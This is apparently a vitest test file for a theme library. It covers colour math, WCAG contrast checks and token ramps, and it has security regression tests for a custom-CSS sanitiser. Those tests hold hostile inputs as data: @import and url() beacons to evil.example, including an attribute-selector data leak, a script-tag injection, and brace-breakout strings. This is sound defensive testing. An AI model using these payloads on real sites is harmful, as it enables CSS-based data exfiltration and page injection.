import { describe, expect, it } from 'vitest';
import {
  ACCENT_SHAPE,
  BRAND_SHAPE,
  CheckDerivedThemeContrast,
  contrastRatio,
  deltaEOK,
  derive,
  DeriveThemeVars,
  emitOverlayCss,
  emitScopedCustomCss,
  FAMILY_ANCHOR,
  generateBrandRamp,
  generateNeutralRamp,
  hexToOKLCH,
  MJ_DEFAULT_SEEDS,
  mixHex,
  MixHexSRGB,
  oklchToHex,
  TERTIARY_SHAPE,
} from '../index.js';

/** OKLab ΔE ~0.02 is roughly one just-noticeable difference; 0.03 allows for MJ's
 *  hand-tuned per-step hue drift that the seed-anchored ramp does not replicate. */
const TOLERANCE = 0.03;

describe('color math', () => {
  it('round-trips hex through OKLCH within a hair', () => {
    for (const hex of ['#0076b6', '#5cc0ed', '#06b6d4', '#1e293b', '#f59e0b', '#ffffff', '#020617']) {
      expect(deltaEOK(hex, oklchToHex(hexToOKLCH(hex)))).toBeLessThan(0.005);
    }
  });

  it('computes WCAG contrast extremes', () => {
    expect(contrastRatio('#ffffff', '#000000')).toBeCloseTo(21, 0);
    expect(contrastRatio('#777777', '#777777')).toBeCloseTo(1, 1);
  });

  it('holds hue when clamping an out-of-gamut OKLCH color', () => {
    // Very high chroma at mid lightness is outside sRGB; hue must survive the clamp.
    const requested = { l: 0.6, c: 0.4, h: 30 };
    const back = hexToOKLCH(oklchToHex(requested));
    expect(Math.abs(back.h - 30)).toBeLessThan(3);
  });
});

describe('derive() reproduces MJ defaults within tolerance', () => {
  const t = derive(MJ_DEFAULT_SEEDS);

  const expectClose = (actual: string, expected: string) =>
    expect(deltaEOK(actual, expected), `${actual} vs ${expected}`).toBeLessThan(TOLERANCE);

  it('light brand family', () => {
    expectClose(t.tokens.light['--mj-brand-primary'], '#0076b6');
    expectClose(t.tokens.light['--mj-brand-primary-hover'], '#006aa3');
    expectClose(t.tokens.light['--mj-brand-primary-active'], '#005a8a');
    expectClose(t.tokens.light['--mj-brand-secondary'], '#092340');
  });

  it('light accent + tertiary', () => {
    expectClose(t.tokens.light['--mj-brand-accent'], '#5cc0ed');
    expectClose(t.tokens.light['--mj-brand-accent-hover'], '#38a9d9');
    expectClose(t.tokens.light['--mj-brand-tertiary'], '#06b6d4');
    expectClose(t.tokens.light['--mj-brand-tertiary-hover'], '#0891b2');
  });

  it('neutrals (text + surface)', () => {
    expectClose(t.tokens.light['--mj-text-primary'], '#1e293b');
    expectClose(t.tokens.light['--mj-bg-surface'], '#ffffff');
    expectClose(t.tokens.light['--mj-bg-page'], '#f8fafc');
    expectClose(t.tokens.dark['--mj-bg-page'], '#0f172a');
    // Derived (not literal) dark card surface still reproduces the historical value.
    expectClose(t.tokens.dark['--mj-bg-surface-card'], '#253347');
  });

  it('dark re-point resolves to lighter brand steps', () => {
    // Dark mode maps primary to brand-400 (MJ #2699cc), lighter than the light-mode 500.
    expectClose(t.tokens.dark['--mj-brand-primary'], '#2699cc');
    expect(hexToOKLCH(t.tokens.dark['--mj-brand-primary']).l).toBeGreaterThan(
      hexToOKLCH(t.tokens.light['--mj-brand-primary']).l,
    );
  });

  it('dark status text pins the 300 step, in lockstep with _tokens.scss (MJ#4564)', () => {
    // These are Tailwind *-300 hexes copied into derive.ts STATUS.*Text300. _tokens.scss
    // resolves --mj-status-*-text to --mj-color-*-300 in dark; ThemeStudio previews read
    // derived.tokens.dark, so the two must not drift apart.
    expect(t.tokens.dark['--mj-status-success-text']).toBe('#86efac');
    expect(t.tokens.dark['--mj-status-warning-text']).toBe('#fcd34d');
    expect(t.tokens.dark['--mj-status-error-text']).toBe('#fca5a5');
    expect(t.tokens.dark['--mj-status-info-text']).toBe('#93c5fd');
  });

  it('on-colors and status hover fills match _tokens.scss in both modes (MJ#3372)', () => {
    // _tokens.scss: on-colors are neutral-900 except light on-primary (white); status hover fills
    // step lighter (400 light, 300 dark) so the dark label stays legible.
    const neutral900 = t.primitives['--mj-color-neutral-900'];
    expect(t.tokens.light['--mj-brand-on-primary']).toBe(t.primitives['--mj-color-neutral-0']);
    expect(t.tokens.dark['--mj-brand-on-primary']).toBe(neutral900);
    for (const mode of ['light', 'dark'] as const) {
      for (const status of ['success', 'warning', 'error', 'info']) {
        expect(t.tokens[mode][`--mj-status-on-${status}`], `${mode} on-${status}`).toBe(neutral900);
      }
    }
    expect(t.tokens.light['--mj-status-success-hover']).toBe('#4ade80');
    expect(t.tokens.light['--mj-status-warning-hover']).toBe('#fbbf24');
    expect(t.tokens.light['--mj-status-error-hover']).toBe('#f87171');
    expect(t.tokens.dark['--mj-status-success-hover']).toBe('#86efac');
    expect(t.tokens.dark['--mj-status-warning-hover']).toBe('#fcd34d');
    expect(t.tokens.dark['--mj-status-error-hover']).toBe('#fca5a5');
  });
});

describe('derived extras', () => {
  const t = derive(MJ_DEFAULT_SEEDS);

  it('emits 10 brand-rooted viz colors, the first near the brand hue', () => {
    for (let i = 1; i <= 10; i++) expect(t.overlayVars[`--mj-viz-${i}`]).toMatch(/^#[0-9a-f]{6}$/);
    const brandHue = hexToOKLCH('#0076b6').h;
    expect(Math.abs(hexToOKLCH(t.overlayVars['--mj-viz-1']).h - brandHue)).toBeLessThan(5);
  });

  it('emits brand-tinted shadows and the shape/type tokens', () => {
    expect(t.overlayVars['--mj-shadow-brand-sm']).toContain('rgba(');
    expect(t.overlayVars['--mj-radius-md']).toBe('8px');
    expect(t.overlayVars['--mj-radius-sm']).toBe('4px');
    expect(t.overlayVars['--mj-font-family']).toContain('Montserrat');
    // Unset fontFamilyDisplay is omitted from overlayVars so container-scoped --mj-font-family
    // overrides flow into headings, while resolved seeds still carry the body font fallback.
    expect(t.overlayVars['--mj-font-family-display']).toBeUndefined();
    expect(t.seeds.fontFamilyDisplay).toBe(t.overlayVars['--mj-font-family']);
    expect(emitOverlayCss('default', t)).not.toContain('--mj-font-family-display:');
  });

  it('allows overriding fontFamilyDisplay independently of fontFamily', () => {
    const custom = derive({
      ...MJ_DEFAULT_SEEDS,
      fontFamilyDisplay: "'Space Grotesk', 'Montserrat', sans-serif",
    });
    expect(custom.overlayVars['--mj-font-family']).toContain('Montserrat');
    expect(custom.overlayVars['--mj-font-family-display']).toBe("'Space Grotesk', 'Montserrat', sans-serif");
    expect(emitOverlayCss('custom', custom)).toContain("--mj-font-family-display: 'Space Grotesk', 'Montserrat', sans-serif;");
  });

  it('follows custom fontFamily for headings when fontFamilyDisplay is unset and merged with MJ_DEFAULT_SEEDS', () => {
    const georgia = "'Georgia', 'Times New Roman', serif";
    const derived = derive({ ...MJ_DEFAULT_SEEDS, fontFamily: georgia });
    expect(derived.overlayVars['--mj-font-family']).toBe(georgia);
    expect(derived.overlayVars['--mj-font-family-display']).toBeUndefined();
    expect(derived.seeds.fontFamilyDisplay).toBe(georgia);
  });

  it('respects the shape (radius) seed', () => {
    const rounded = derive({ ...MJ_DEFAULT_SEEDS, radius: 12 });
    expect(rounded.overlayVars['--mj-radius-md']).toBe('12px');
    expect(rounded.overlayVars['--mj-radius-lg']).toBe('18px');
  });

  it('serializes an overlay scoped to the theme id', () => {
    const css = emitOverlayCss('acme', t);
    expect(css).toContain('[data-theme-overlay="acme"]');
    expect(css).toContain('--mj-color-brand-500:');
    expect(css).toContain('--mj-viz-1:');
  });

  it('applies advanced token overrides over the derived vars (override wins)', () => {
    const css = emitOverlayCss('acme', t, { overrides: { '--mj-brand-primary': '#ff0000', '--mj-radius-md': '999px' } });
    expect(css).toContain('--mj-brand-primary: #ff0000;');
    expect(css).toContain('--mj-radius-md: 999px;');
    // an unrelated derived var is still present
    expect(css).toContain('--mj-viz-1:');
  });

  it('appends raw custom CSS auto-scoped under the overlay selector', () => {
    const css = emitOverlayCss('acme', t, { customCss: '.mj-shell { background: red; }' });
    // two blocks scoped to the same overlay: the token block + the custom block
    expect(css.match(/\[data-theme-overlay="acme"\]/g)?.length).toBe(2);
    expect(css).toContain('.mj-shell { background: red; }');
  });

  it('omits the custom block when customCss is blank/whitespace', () => {
    const css = emitOverlayCss('acme', t, { customCss: '   ' });
    expect(css.match(/\[data-theme-overlay="acme"\]/g)?.length).toBe(1);
  });

  it('hoists @keyframes out of the scoped wrapper (nesting forbids it inside)', () => {
    const custom = '@keyframes spin { from { opacity: 0; } to { opacity: 1; } }\nmj-app-switcher { animation: spin 2s infinite; }';
    const css = emitOverlayCss('acme', t, { customCss: custom });
    // @keyframes must appear at top level, NOT inside the overlay block
    const kfIndex = css.indexOf('@keyframes spin');
    const scopedIndex = css.lastIndexOf('[data-theme-overlay="acme"] {\nmj-app-switcher');
    expect(kfIndex).toBeGreaterThan(-1);
    expect(scopedIndex).toBeGreaterThan(kfIndex); // keyframes emitted before the wrapped rule
    // the keyframes line is not indented inside a wrapper brace right before it
    expect(css).toContain('mj-app-switcher { animation: spin 2s infinite; }');
  });

  it('strips @import from custom CSS (security: no cross-origin pulls from an overlay)', () => {
    const custom = '@import url("https://evil.example/x.css");\n@keyframes spin { from { opacity: 0; } }\n.mj-shell { color: red; }';
    const css = emitOverlayCss('acme', t, { customCss: custom });
    expect(css).not.toContain('@import');
    expect(css).not.toContain('evil.example');
    // neighbours survive: the hoistable block and the scoped rule are both intact
    expect(css).toContain('@keyframes spin');
    expect(css).toContain('.mj-shell { color: red; }');
  });

  it('strips a vendor-prefixed / unterminated @import without eating the rest', () => {
    const css = emitOverlayCss('acme', t, { customCss: '@-webkit-import url(x.css);\n.a { color: red; }' });
    expect(css).not.toContain('import');
    expect(css).toContain('.a { color: red; }');
    // unterminated @import at the very end simply disappears
    const tail = emitOverlayCss('acme', t, { customCss: '.b { color: blue; }\n@import url(y.css)' });
    expect(tail).not.toContain('@import');
    expect(tail).toContain('.b { color: blue; }');
  });

  it('SEC-59: rejects unbalanced braces, strips escaped @import/@font-face, blocks url()/expression(), and sanitizes EmitOverlayCss keys/values/themeId', () => {
    // Unbalanced brace breakout must fail closed (empty custom CSS output)
    const breakout = emitOverlayCss('acme', t, {
      customCss: '} body { display: none !important; } [data-theme-overlay="acme"] { color: red; }',
    });
    expect(breakout).not.toContain('display: none');
    expect(breakout.match(/\[data-theme-overlay="acme"\]/g)?.length).toBe(1);

    // Block-form @import { a: 1; } must NOT stop at the inner `;` and leave an unmatched `}` that escapes the overlay wrapper
    const blockImportBreakout = emitOverlayCss('acme', t, {
      customCss: '@import { a: 1; } body { display: none !important; } .x { color: green; }',
    });
    expect(blockImportBreakout).not.toContain('@import');
    expect(blockImportBreakout).not.toMatch(/\[data-theme-overlay="acme"\]\s*\{\s*\}/);
    // Verify no rule escapes the `[data-theme-overlay="acme"] { ... }` wrapper: every brace after the custom block header stays at depth >= 1 until the final `}`
    const customSectionIdx = blockImportBreakout.lastIndexOf('[data-theme-overlay="acme"] {');
    const customSection = blockImportBreakout.slice(customSectionIdx);
    let depth = 0;
    let exitedWrapperEarly = false;
    let sawOpen = false;
    for (let idx = 0; idx < customSection.length; idx++) {
      if (customSection[idx] === '{') {
        depth++;
        sawOpen = true;
      } else if (customSection[idx] === '}') {
        depth--;
        if (sawOpen && depth === 0 && customSection.slice(idx + 1).trim().length > 0) {
          exitedWrapperEarly = true;
        }
      }
    }
    expect(exitedWrapperEarly).toBe(false);
    expect(depth).toBe(0);

    // CSS-escaped @import and @font-face must be stripped
    const escapedAtRules = emitOverlayCss('acme', t, {
      customCss: '@\\69mport url("https://evil.example/a.css");\n@\\66ont-face { font-family: x; src: url("https://evil.example/f.woff2"); }\n.safe { color: green; }',
    });
    expect(escapedAtRules).not.toContain('evil.example');
    expect(escapedAtRules).not.toContain('font-face');
    expect(escapedAtRules).toContain('.safe { color: green; }');

    // External url() / escaped u\72l() / </style> inside scoped rules must be rejected
    const beacon = emitOverlayCss('acme', t, {
      customCss: 'input[value^="a"] { background: u\\72l("https://evil.example/leak?c=a"); }',
    });
    expect(beacon).not.toContain('evil.example');
    expect(beacon).not.toContain('input[value');

    const closeStyle = emitOverlayCss('acme', t, {
      customCss: '.x { content: "</style><script>alert(1)</script>"; }',
    });
    expect(closeStyle).not.toContain('<script>');

    // EmitOverlayCss sanitizes themeId and filters unsafe override keys/values
    const sanitized = emitOverlayCss('acme"] { } body { color: red; } [x="', t, {
      overrides: {
        '--mj-brand-primary': '#112233',
        '--mj-bad-breakout': '#fff; } body { background: red } .x { --a: 1',
        '--mj-bad-url': 'url(https://evil.example/x.png)',
        'not-a-custom-prop': 'red',
      },
    });
    expect(sanitized).toContain('--mj-brand-primary: #112233;');
    expect(sanitized).not.toContain('background: red');
    expect(sanitized).not.toContain('evil.example');
    expect(sanitized).not.toContain('not-a-custom-prop');
    expect(sanitized).not.toContain('body { color: red; }');
  });

  it('SEC-59 red-team regressions: blocks unescaped newlines in strings, @keyframes semicolon splice, and outside-quote escape desync', () => {
    // Breakout A: unescaped \n, \r, \f inside CSS string terminates string per CSS Syntax §4.3.5
    for (const nl of ['\n', '\r', '\f']) {
      const newlineBreakout = emitOverlayCss('acme', t, {
        customCss: `.a { content: "${nl}} } body { display: none !important; } .x { content: " ; }`,
      });
      expect(newlineBreakout).not.toContain('display: none');
      expect(newlineBreakout.match(/\[data-theme-overlay="acme"\]/g)?.length).toBe(1);
    }

    // Breakout B: malformed `@keyframes x; body { ... }` must NOT splice `body { ... }` into top-level hoisted CSS
    const semicolonSplice = emitOverlayCss('acme', t, {
      customCss: '@keyframes x; body { display: none !important; }',
    });
    const lastOverlayIdx = semicolonSplice.lastIndexOf('[data-theme-overlay="acme"] {');
    const bodyRuleIdx = semicolonSplice.indexOf('body { display: none !important; }');
    expect(semicolonSplice).not.toContain('@keyframes x');
    // Either rejected completely or strictly contained INSIDE the final [data-theme-overlay="acme"] { ... } block
    expect(bodyRuleIdx === -1 || bodyRuleIdx > lastOverlayIdx).toBe(true);

    // Escape desync: outside-quote backslash escape (e.g. `\"` or `\{`) must not desync quote/brace depth in splitAndSanitizeAtRules
    const escapedOutsideQuote = emitOverlayCss('acme', t, {
      customCss: '.a\\{b { color: red; } .c\\"" { color: blue; }',
    });
    // `.""` has an unmatched unescaped quote, so it must fail closed; escaped `\{` alone stays balanced & scoped
    expect(escapedOutsideQuote.match(/\[data-theme-overlay="acme"\]/g)?.length).toBe(1);

    const escapedIdent = emitOverlayCss('acme', t, {
      customCss: '.a\\{b { color: red; } @keyframes spin { from { opacity: 0; } to { opacity: 1; } }',
    });
    expect(escapedIdent).toContain('@keyframes spin');
    expect(escapedIdent).toContain('.a\\{b { color: red; }');
    const escapedIdentOverlayIdx = escapedIdent.lastIndexOf('[data-theme-overlay="acme"] {');
    expect(escapedIdent.indexOf('.a\\{b')).toBeGreaterThan(escapedIdentOverlayIdx);
  });
});

describe('contrast validation', () => {
  const derived = derive(MJ_DEFAULT_SEEDS);
  const report = derived.contrast;

  it('passes every light-mode pair for the MJ default theme', () => {
    expect(report.light.every((c) => c.passes)).toBe(true);
  });

  it('passes every dark-mode pair for the MJ default theme', () => {
    const failing = report.dark.filter((c) => !c.passes).map((c) => `${c.name} (${c.ratio}:1)`);
    expect(failing).toEqual([]);
  });

  it('measures every filled-button label at the 4.5:1 normal-text bar, at rest, hover and active (MJ#3372)', () => {
    // A 14px semibold button label is not WCAG "large text", so 3:1 is the wrong bar. The old
    // 3:1 check let dark primary (white on brand-400, 3.23:1) pass and never looked at status fills.
    const labelPairs = [
      'text-on-primary', 'text-on-primary (hover)', 'text-on-primary (active)',
      'text-on-success', 'text-on-success (hover)',
      'text-on-warning', 'text-on-warning (hover)',
      'text-on-error', 'text-on-error (hover)', 'text-on-info',
    ];
    for (const mode of ['light', 'dark'] as const) {
      for (const name of labelPairs) {
        const check = report[mode].find((c) => c.name === name);
        expect(check, `${mode} ${name}`).toBeDefined();
        expect(check?.required, `${mode} ${name}`).toBe(4.5);
        expect(check?.passes, `${mode} ${name} (${check?.ratio}:1)`).toBe(true);
      }
    }
  });

  it('suggests a working clamp when an on-color pair fails', () => {
    // White over a brand-300-like fill (the pre-MJ#3372 dark hover) is ~2.6:1.
    const tokens = { ...derived.tokens.dark, '--mj-brand-on-primary': '#ffffff', '--mj-brand-primary-hover': '#4dabd5' };
    const hover = CheckDerivedThemeContrast(tokens, tokens).dark.find((c) => c.name === 'text-on-primary (hover)');
    expect(hover?.passes).toBe(false);
    expect(hover?.suggestion?.hex).toMatch(/^#[0-9a-f]{6}$/);
    expect(contrastRatio(hover!.fg, hover!.suggestion!.hex)).toBeGreaterThanOrEqual(hover!.required);
  });

  it('re-declares dark text tiers on elevated and overlay surfaces to clear WCAG AA (Ramp B contrast table)', () => {
    // On dark elevated/overlay surfaces (neutral-700), global dark muted (neutral-400, ~4.04:1)
    // and link (brand-300, ~3.99:1) fall under the 4.5:1 AA bar. Ramp B steps elevated and
    // overlay text one primitive brighter while leaving base and sunken untouched.
    const dark = derived.tokens.dark;
    expect(contrastRatio(dark['--mj-text-muted'], dark['--mj-surface-elevated-bg'])).toBeLessThan(4.5);
    expect(contrastRatio(dark['--mj-text-link'], dark['--mj-surface-elevated-bg'])).toBeLessThan(4.5);
    expect(contrastRatio(dark['--mj-surface-base-text-muted'], dark['--mj-surface-base-bg'])).toBeGreaterThanOrEqual(4.5);

    const elevatedPairs = [
      'text-primary-on-elevated',
      'text-secondary-on-elevated',
      'text-muted-on-elevated',
      'link-on-elevated',
      'link-on-elevated (hover)',
    ];
    for (const pairName of elevatedPairs) {
      const check = report.dark.find((c) => c.name === pairName);
      expect(check, pairName).toBeDefined();
      expect(check?.passes, `${pairName} (${check?.ratio}:1)`).toBe(true);
      expect(check?.ratio).toBeGreaterThanOrEqual(4.5);
    }

    expect(dark['--mj-surface-overlay-text-secondary']).toBe(dark['--mj-surface-elevated-text-secondary']);
    expect(dark['--mj-surface-overlay-text-muted']).toBe(dark['--mj-surface-elevated-text-muted']);
    expect(dark['--mj-surface-overlay-text-link']).toBe(dark['--mj-surface-elevated-text-link']);
    expect(dark['--mj-surface-overlay-text-link-hover']).toBe(dark['--mj-surface-elevated-text-link-hover']);
  });

  it('verifies WCAG AA contrast across all five Ramp B surfaces (canvas, sunken, base, elevated, overlay) in light and dark modes', () => {
    const report2 = CheckDerivedThemeContrast(derived.tokens.light, derived.tokens.dark);
    expect(report2).toBeDefined();

    const expectedSurfaces = ['canvas', 'sunken', 'surface', 'elevated', 'overlay'];
    for (const mode of ['light', 'dark'] as const) {
      for (const surface of expectedSurfaces) {
        const primaryCheck = report2[mode].find((c) => c.name === `text-primary-on-${surface}`);
        expect(primaryCheck, `${mode} text-primary-on-${surface}`).toBeDefined();
        expect(primaryCheck?.passes, `${mode} text-primary-on-${surface} (${primaryCheck?.ratio}:1)`).toBe(true);
        expect(primaryCheck?.ratio).toBeGreaterThanOrEqual(4.5);

        const secondaryCheck = report2[mode].find((c) => c.name === `text-secondary-on-${surface}`);
        expect(secondaryCheck, `${mode} text-secondary-on-${surface}`).toBeDefined();
        expect(secondaryCheck?.passes, `${mode} text-secondary-on-${surface} (${secondaryCheck?.ratio}:1)`).toBe(true);
        expect(secondaryCheck?.ratio).toBeGreaterThanOrEqual(4.5);
      }
    }
  });

  it('provides selected surface tokens and ensures muted text promoted on selected surface clears WCAG AA', () => {
    const derivedVars = DeriveThemeVars(MJ_DEFAULT_SEEDS);
    const light = derivedVars.tokens.light;
    const dark = derivedVars.tokens.dark;

    expect(light['--mj-surface-base-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(light['--mj-surface-elevated-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(light['--mj-surface-overlay-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(light['--mj-surface-sunken-border']).toBe(light['--mj-border-subtle']);
    expect(light['--mj-surface-base-border']).toBe(light['--mj-border-default']);
    expect(light['--mj-surface-elevated-border']).toBe(light['--mj-border-default']);
    expect(light['--mj-surface-overlay-border']).toBe(light['--mj-border-strong']);
    expect(light['--mj-surface-base-border-selected']).toBe(light['--mj-brand-primary']);
    expect(dark['--mj-surface-base-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(dark['--mj-surface-elevated-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(dark['--mj-surface-overlay-bg-selected']).toMatch(/^#[0-9a-f]{6}$/);
    expect(dark['--mj-surface-sunken-border']).toBe(dark['--mj-border-subtle']);
    expect(dark['--mj-surface-base-border']).toBe(dark['--mj-border-default']);
    expect(dark['--mj-surface-elevated-border']).toBe(dark['--mj-border-default']);
    expect(dark['--mj-surface-overlay-border']).toBe(dark['--mj-border-strong']);
    expect(dark['--mj-surface-base-border-selected']).toBe(dark['--mj-brand-primary']);

    // Muted text promoted to secondary on selected surface clears 4.5:1 AA
    expect(contrastRatio(light['--mj-surface-text-muted-selected'], light['--mj-surface-base-bg-selected'])).toBeGreaterThanOrEqual(4.5);
    expect(contrastRatio(dark['--mj-surface-text-muted-selected'], dark['--mj-surface-base-bg-selected'])).toBeGreaterThanOrEqual(4.5);

    // Selected surface fills mix in sRGB (matching CSS color-mix(in srgb, ...)) rather than linear light
    expect(MixHexSRGB('#ffffff', '#0076b6', 0.08)).toBe('#ebf4f9');
    expect(light['--mj-surface-base-bg-selected']).toBe(MixHexSRGB(light['--mj-surface-base-bg'], light['--mj-brand-primary'], 0.08));
    expect(dark['--mj-surface-base-bg-selected']).toBe(MixHexSRGB(dark['--mj-surface-base-bg'], dark['--mj-brand-primary'], 0.08));

    // Sunken muted/link and selected muted pairs are included and pass WCAG AA in BuildContrastReport
    for (const mode of ['light', 'dark'] as const) {
      for (const pairName of [
        'text-muted-on-sunken',
        'link-on-sunken',
        'link-on-sunken (hover)',
        'text-muted-on-base (selected)',
        'text-muted-on-elevated (selected)',
      ]) {
        const check = derivedVars.contrast[mode].find((c) => c.name === pairName);
        expect(check, `${mode} ${pairName}`).toBeDefined();
        expect(check?.passes, `${mode} ${pairName} (${check?.ratio}:1)`).toBe(true);
        expect(check?.ratio).toBeGreaterThanOrEqual(4.5);
      }
    }

    // Scoped overlays re-declare radius role tokens so changing the radius seed updates role consumers
    expect(derivedVars.overlayVars['--mj-radius-control']).toBe('var(--mj-radius-md)');
    expect(derivedVars.overlayVars['--mj-radius-surface']).toBe('var(--mj-radius-lg)');
    expect(derivedVars.overlayVars['--mj-radius-overlay']).toBe('var(--mj-radius-lg)');
    expect(derivedVars.overlayVars['--mj-radius-pill']).toBe('var(--mj-radius-full)');
  });
});

describe('ramp structure', () => {
  // 350/450 are interpolated hover steps that sit off the main lightness curve by
  // design (MJ's measured shape), so monotonicity is asserted over the main steps.
  const MAIN_STEPS = [50, 100, 200, 300, 400, 500, 600, 700, 800, 900];
  const lightnessOf = (ramp: Record<number, string>, step: number) => hexToOKLCH(ramp[step]).l;

  it('brand/accent/tertiary ramps darken monotonically across main steps for an arbitrary seed', () => {
    const families: Array<[typeof BRAND_SHAPE, number, string]> = [
      [BRAND_SHAPE, FAMILY_ANCHOR.brand, '#7c3aed'],
      [ACCENT_SHAPE, FAMILY_ANCHOR.accent, '#e11d48'],
      [TERTIARY_SHAPE, FAMILY_ANCHOR.tertiary, '#0f766e'],
    ];
    for (const [shape, anchor, seed] of families) {
      const ramp = generateBrandRamp(shape, anchor, seed, 1);
      const steps = MAIN_STEPS.filter((s) => ramp[s] !== undefined);
      for (let i = 1; i < steps.length; i++) {
        // small epsilon absorbs hex quantization at the gamut boundary
        expect(lightnessOf(ramp, steps[i]), `${seed} step ${steps[i]}`).toBeLessThan(
          lightnessOf(ramp, steps[i - 1]) + 0.002,
        );
      }
    }
  });

  it('neutral ramp darkens monotonically from 0 through 950', () => {
    const ramp = generateNeutralRamp(hexToOKLCH('#7c3aed').h, 0.037);
    const steps = Object.keys(ramp).map(Number).sort((a, b) => a - b);
    for (let i = 1; i < steps.length; i++) {
      expect(lightnessOf(ramp, steps[i])).toBeLessThan(lightnessOf(ramp, steps[i - 1]) + 0.002);
    }
  });
});

describe('degenerate + override inputs', () => {
  const VALID_HEX = /^#[0-9a-f]{6}$/;

  it('derives cleanly from achromatic seeds (black / white / mid-gray)', () => {
    for (const primary of ['#000000', '#ffffff', '#808080']) {
      const t = derive({ primary });
      const all = { ...t.overlayVars, ...t.tokens.light, ...t.tokens.dark };
      for (const [name, value] of Object.entries(all)) {
        expect(value, `${primary} → ${name}`).not.toContain('NaN');
      }
      for (let i = 1; i <= 10; i++) {
        expect(t.overlayVars[`--mj-viz-${i}`]).toMatch(VALID_HEX);
      }
    }
  });

  it('cycles a short vizPalette override to fill all 10 slots', () => {
    const t = derive({ ...MJ_DEFAULT_SEEDS, vizPalette: ['#ff0000', '#00ff00', '#0000ff'] });
    expect(t.overlayVars['--mj-viz-1']).toBe('#ff0000');
    expect(t.overlayVars['--mj-viz-4']).toBe('#ff0000');
    expect(t.overlayVars['--mj-viz-5']).toBe('#00ff00');
    expect(t.overlayVars['--mj-viz-10']).toBe('#ff0000');
  });

  it('truncates a long vizPalette override to 10 slots', () => {
    const eleven = Array.from({ length: 11 }, (_, i) => `#0000${(10 + i).toString(16).padStart(2, '0')}`);
    const t = derive({ ...MJ_DEFAULT_SEEDS, vizPalette: eleven });
    expect(t.overlayVars['--mj-viz-10']).toBe(eleven[9]);
    expect(t.overlayVars['--mj-viz-11']).toBeUndefined();
  });

  it('guards the public color surface against non-finite inputs', () => {
    expect(oklchToHex({ l: 0.5, c: 0.1, h: NaN })).toMatch(VALID_HEX);
    expect(oklchToHex({ l: NaN, c: NaN, h: Infinity })).toMatch(VALID_HEX);
    expect(mixHex('#112233', '#ffffff', NaN)).toBe('#112233');
  });

  it('preserves standard scroll-behavior and overscroll-behavior while still blocking legacy IE behavior and -moz-binding', () => {
    const safeCss = 'a { scroll-behavior: smooth; overscroll-behavior: contain; }';
    const scoped = emitScopedCustomCss('[data-theme-overlay="t1"]', safeCss);
    expect(scoped).toContain('scroll-behavior: smooth');
    expect(scoped).toContain('overscroll-behavior: contain');

    expect(emitScopedCustomCss('[data-theme-overlay="t1"]', 'a { behavior: url(xss.htc); }')).toBe('');
    expect(emitScopedCustomCss('[data-theme-overlay="t1"]', 'a { behavior: foo; }')).toBe('');
    expect(emitScopedCustomCss('[data-theme-overlay="t1"]', 'a { -moz-binding: url(x.xml); }')).toBe('');
  });
});
